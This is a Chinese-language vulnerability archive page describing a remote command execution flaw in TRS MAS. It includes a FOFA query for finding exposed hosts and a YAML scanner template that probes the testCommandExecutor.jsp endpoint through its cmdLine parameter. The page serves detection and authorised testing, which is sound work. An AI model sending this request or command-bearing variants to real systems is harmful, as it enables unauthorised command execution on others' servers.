---
title: 'trs-mas-remote-command-exec: 拓尔思-MAS RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: trs mas
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/trs-mas-remote-command-exec.yaml
biupoc_url: https://poc.biu.life/ti/p4ZPiEk9srRbnPZPjg5APdI2hFdVWTlctGpa5AdviX1HGQMvY5v5S15iSqY69tw1WyjCx_pYiGPxMSxA8j_w8Ld_CqhvTDE
references:
- https://github.com/MY0723/2022-Hvv-POC/blob/main/TRS-MAS%20%E6%B5%8B%E8%AF%95%E6%96%87%E4%BB%B6%20testCommandExecutor.jsp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/960486.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%8B%93%E5%B0%94%E6%80%9D-TRS-testCommandExecutor.jsp-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4069.html
- https://avd.aliyun.com/detail?id=AVD-2022-1418797
- https://vlambda.com/wz_7impG6Bqbga.html
- https://www.buaq.net/go-120617.html
- https://cloud.tencent.com/developer/article/2326775
---

# trs-mas-remote-command-exec: 拓尔思-MAS RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p4ZPiEk9srRbnPZPjg5APdI2hFdVWTlctGpa5AdviX1HGQMvY5v5S15iSqY69tw1WyjCx_pYiGPxMSxA8j_w8Ld_CqhvTDE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：trs mas
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="拓尔思-MAS"

## PoC

```yaml
id: trs-mas-remote-command-exec

info:
  name: 拓尔思-MAS RCE
  author: xpoc
  severity: critical
  verified: true
  description: |
    FOFA: app="拓尔思-MAS"
  reference:
    - https://mp.weixin.qq.com/s/VECQ2fn7PptQHsVkNo8rQQ
  tags: trs,rce
  created: 2023/06/22

set:
    r1: randomInt(1000000, 2000000)
    r2: randomInt(2000000, 3000000)
rules:
    r0:
        request:
            method: GET
            path: /mas/sysinfo/testCommandExecutor.jsp?cmdLine=type%20{{r1}}%20+%20{{r2}}&workDir=&pathEnv=&libPathEnv=
        expression: response.status == 200 && response.body.bcontains(bytes(string(r1 + r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_trs-mas-remote-command-exec-拓尔思-mas-rce.yaml`](../../pocs/2025/2025_trs-mas-remote-command-exec-拓尔思-mas-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/trs-mas-remote-command-exec.yaml
- https://github.com/MY0723/2022-Hvv-POC/blob/main/TRS-MAS%20%E6%B5%8B%E8%AF%95%E6%96%87%E4%BB%B6%20testCommandExecutor.jsp%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/960486.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%8B%93%E5%B0%94%E6%80%9D-TRS-testCommandExecutor.jsp-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4069.html
- https://avd.aliyun.com/detail?id=AVD-2022-1418797
- https://vlambda.com/wz_7impG6Bqbga.html
- https://www.buaq.net/go-120617.html
- https://cloud.tencent.com/developer/article/2326775
